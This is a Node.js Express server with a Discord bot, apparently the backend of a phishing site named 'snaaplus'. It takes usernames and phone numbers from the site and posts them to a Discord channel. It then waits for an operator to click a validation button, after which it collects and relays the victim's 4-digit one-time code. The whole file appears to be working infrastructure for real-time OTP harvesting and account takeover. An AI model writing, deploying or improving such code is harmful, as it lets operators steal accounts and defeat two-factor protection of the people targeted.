const { Client, GatewayIntentBits, ActionRowBuilder, ButtonBuilder, ButtonStyle, EmbedBuilder } = require('discord.js');
const express = require('express');
const cors = require('cors');

const app = express();
app.use(express.json());

// Autorise ton site Vercel (et le local pour tests)
app.use(cors({
    origin: ['https://snaaplus.vercel.app', 'http://localhost:3000'],
    methods: ['GET', 'POST'],
    credentials: true
}));

const client = new Client({
    intents: [
        GatewayIntentBits.Guilds,
        GatewayIntentBits.GuildMessages
    ]
});

const TOKEN = process.env.DISCORD_TOKEN;
const CHANNEL_ID = "1570473262553501779";
const ROLE_ID = "1570494718100504606";

// Stockage temporaire de la validation admin (clé: username, valeur: true/false)
const sessionsValidees = new Map();

client.once('clientReady', () => {
    console.log(`Bot connecté en tant que ${client.user.tag} !`);
});

// 1. Étape 1 : Réception du formulaire (pseudo + téléphone) -> Envoie le message avec bouton sur Discord
app.post('/api/verify', async (req, res) => {
    const { username, phone } = req.body;
    if (!username || !phone) {
        return res.status(400).json({ error: "Données manquantes" });
    }

    sessionsValidees.set(username, false);

    try {
        const channel = await client.channels.fetch(CHANNEL_ID);
        if (!channel) {
            return res.status(404).json({ error: "Salon introuvable" });
        }

        const embed = new EmbedBuilder()
            .setTitle("Informations")
            .setColor(16312064)
            .addFields(
                { name: "user", value: `\`${username}\``, inline: true },
                { name: "tel", value: `\`${phone}\``, inline: true }
            )
            .setTimestamp();

        const row = new ActionRowBuilder()
            .addComponents(
                new ButtonBuilder()
                    .setCustomId(`valider_${username}`)
                    .setLabel('Valider la vérification')
                    .setStyle(ButtonStyle.Success)
            );

        await channel.send({
            content: `**Formulaire reçu !** <@&${ROLE_ID}>`,
            embeds: [embed],
            components: [row]
        });

        return res.json({ success: true, message: "Message envoyé sur Discord !" });
    } catch (erreur) {
        console.error("Erreur /api/verify :", erreur);
        return res.status(500).json({ error: "Erreur serveur" });
    }
});

// 2. Le site web vérifie si l'admin a cliqué sur le bouton Discord
app.get('/api/check-status/:username', (req, res) => {
    const username = req.params.username;
    const estValide = sessionsValidees.get(username) || false;
    return res.json({ validated: estValide });
});

// 3. Étape 2 : Réception du code à 4 chiffres envoyé par le site
app.post('/api/verify-code', async (req, res) => {
    const { username, code } = req.body;
    if (!username || !code) {
        return res.status(400).json({ error: "Données manquantes" });
    }

    try {
        const channel = await client.channels.fetch(CHANNEL_ID);
        if (!channel) {
            return res.status(404).json({ error: "Salon introuvable" });
        }

        const embed = new EmbedBuilder()
            .setTitle("OTP")
            .setColor(3066993)
            .addFields(
                { name: "user", value: `\`${username}\``, inline: true },
                { name: "code:", value: `\`${code}\``, inline: true }
            )
            .setTimestamp();

        await channel.send({
            content: `**OTP reçu :** <@&${ROLE_ID}>`,
            embeds: [embed]
        });

        return res.json({ success: true, message: "Code transmis sur Discord !" });
    } catch (erreur) {
        console.error("Erreur /api/verify-code :", erreur);
        return res.status(500).json({ error: "Erreur serveur" });
    }
});

// 4. Gestion du clic sur le bouton Discord par l'administrateur
client.on('interactionCreate', async interaction => {
    if (!interaction.isButton()) return;

    if (interaction.customId.startsWith('valider_')) {
        const username = interaction.customId.replace('valider_', '');
        sessionsValidees.set(username, true);

        await interaction.reply({
            content: `Vous allez recevoir le code a 4 chiffres...`,
            ephemeral: true
        });
    }
});

// Port dynamique requis par Railway
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Serveur API démarré sur le port ${PORT}`);
});

// Connexion sécurisée du bot Discord
if (!TOKEN || typeof TOKEN !== 'string' || !TOKEN.trim()) {
    console.error("ERREUR : La variable d'environnement DISCORD_TOKEN est manquante ou vide sur Railway.");
} else {
    client.login(TOKEN.trim()).catch(err => {
        console.error("Échec de connexion du bot Discord :", err);
    });
}
